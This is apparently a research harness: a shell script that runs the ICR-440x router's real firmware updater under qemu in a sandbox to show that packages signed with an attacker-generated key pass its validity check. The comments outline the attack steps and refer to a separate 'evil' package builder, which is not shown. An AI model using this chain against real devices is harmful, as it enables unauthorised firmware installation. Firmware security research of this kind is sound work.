#!/bin/sh
# emulate_fwupdate.sh <extracted_vendor_rootfs> <workdir> <attacker_pub.pem> <pkg1.bin> [pkg2.bin]
#
# Runs the REAL vendor updater of ICR-440x 6.5.4 (/usr/sbin/fwupdate -> /usr/bin/abox, ARM aarch64) on the
# given package(s), in order, exactly like "fwupdate -i <pkg>" does on the device, and prints what it does.
#
# How: every vendor binary executes unmodified under "qemu-aarch64 -L /" (user-mode emulation) inside a
# bubblewrap sandbox whose / is a COPY of the extracted rootfs (read-only), as uid 0, with device-identical
# paths. /tmp, /etc/ssl and /var are tmpfs; /etc/ssl/pubkey.pem is initialised with the shipped vendor key.
# This qemu-user build cannot hand over a guest execve() of another guest ELF (ENOEXEC, binfmt_misc absent),
# so /bin/sh, /bin/rm and the PATH look-ups abox performs are bridged by the static launcher xl.c, which
# re-invokes qemu for the *vendor* binary and logs every command abox hands out (printed after each run).
# The launcher refuses the flash step ('cat /dev/zero|/tmp/rootfs > <partition>'), so nothing is flashed.
#
# Host prerequisites: qemu-aarch64 (static), bwrap, gcc (static libc), dash + glibc loader, /proc.
# Nothing outside <workdir> is written; the firmware itself is never touched.
#
#   # 1. extract the rootfs (zip -> gzip -> tar -> ext4 image "rootfs"): e.g. debugfs -R "rdump / R" rootfs
#   # 2. openssl genrsa -out attacker.key 4096 ; openssl rsa -in attacker.key -pubout -out attacker_pub.pem
#   # 3. python3 build_evil_pkg.py stageA.bin attacker.key stageA ; python3 build_evil_pkg.py stageB.bin attacker.key stageB
#   # 4. sh emulate_fwupdate.sh R ./work attacker_pub.pem stageA.bin stageB.bin      -> "Checking firmware validity... ok"
#      sh emulate_fwupdate.sh R ./work attacker_pub.pem control.bin                 -> "invalid image" (rejected)
set -e
ROOTFS=$(realpath "$1"); WD=$(realpath -m "$2"); PUB=$(realpath "$3"); shift 3
HERE=$(cd "$(dirname "$0")" && pwd)
command -v bwrap >/dev/null && command -v gcc >/dev/null && [ -x /usr/bin/qemu-aarch64 ]
[ -d "$ROOTFS/etc/ssl" ] && [ -x "$ROOTFS/usr/bin/abox" ] || { echo "not an extracted ICR-440x rootfs: $ROOTFS"; exit 2; }
umask 022
# ---- sandbox root = copy of the vendor rootfs + exec shims (the shims live only in this copy) ----
J=$WD/jail; rm -rf "$J" "$WD/xl"; mkdir -p "$WD" "$J" "$J/wrappers" "$J/host/lib"
cp -a "$ROOTFS/." "$J/"
gcc -O1 -static -o "$WD/xl" "$HERE/xl.c"
rm -f "$J/bin/sh" "$J/bin/rm"                                        # they are symlinks to busybox: replace, do not write through
printf '#!/host/xl /bin/busybox:sh\n' > "$J/bin/sh"                 # abox: process_exec("/bin/sh", {"-c", cmd})
[ -e "$ROOTFS/bin/rm" ] && printf '#!/host/xl /bin/busybox:rm\n' > "$J/bin/rm"   # abox: /bin/sh -c "/bin/rm -f /tmp/rootfs*"
for d in bin sbin usr/bin usr/sbin; do
  for f in "$J/$d"/*; do b=$(basename "$f"); [ "$b" = sh ] && continue; [ -e "$f" ] || continue
    if [ -L "$f" ] && [ "$(readlink "$f")" = busybox ]; then printf '#!/host/xl /bin/busybox:%s\n' "$b" > "$J/wrappers/$b"
    elif [ -f "$f" ] && [ ! -L "$f" ]; then printf '#!/host/xl /%s\n' "${f#"$J"/}" > "$J/wrappers/$b"; fi
  done
done
chmod 755 "$J/bin/sh" "$J/bin/rm" "$J/wrappers/"*
cp "$HERE/abox.sh" "$J/host/abox.sh"
for p in qemu xl sh ld.so pubkey.vendor.pem attacker_pub.pem; do : > "$J/host/$p"; done
# ---- enter the sandbox ----
B="bwrap --unshare-user --uid 0 --gid 0 --unshare-ipc --unshare-uts --unshare-cgroup --unshare-net --die-with-parent
 --ro-bind $J / --ro-bind /proc /proc
 --ro-bind /usr/bin/qemu-aarch64 /host/qemu --ro-bind $WD/xl /host/xl
 --ro-bind /lib/x86_64-linux-gnu /host/lib --ro-bind /lib64/ld-linux-x86-64.so.2 /host/ld.so --ro-bind /bin/dash /host/sh
 --ro-bind $ROOTFS/etc/ssl/pubkey.pem /host/pubkey.vendor.pem --ro-bind $PUB /host/attacker_pub.pem --dev /dev
 --size 67108864 --tmpfs /tmp --size 4194304 --tmpfs /etc/ssl --size 16777216 --tmpfs /var"
n=0; for p in "$@"; do n=$((n+1)); B="$B --ro-bind $(realpath "$p") /tmp/pkg$n.bin"; done
exec $B -- /host/ld.so --library-path /host/lib /host/sh /host/abox.sh
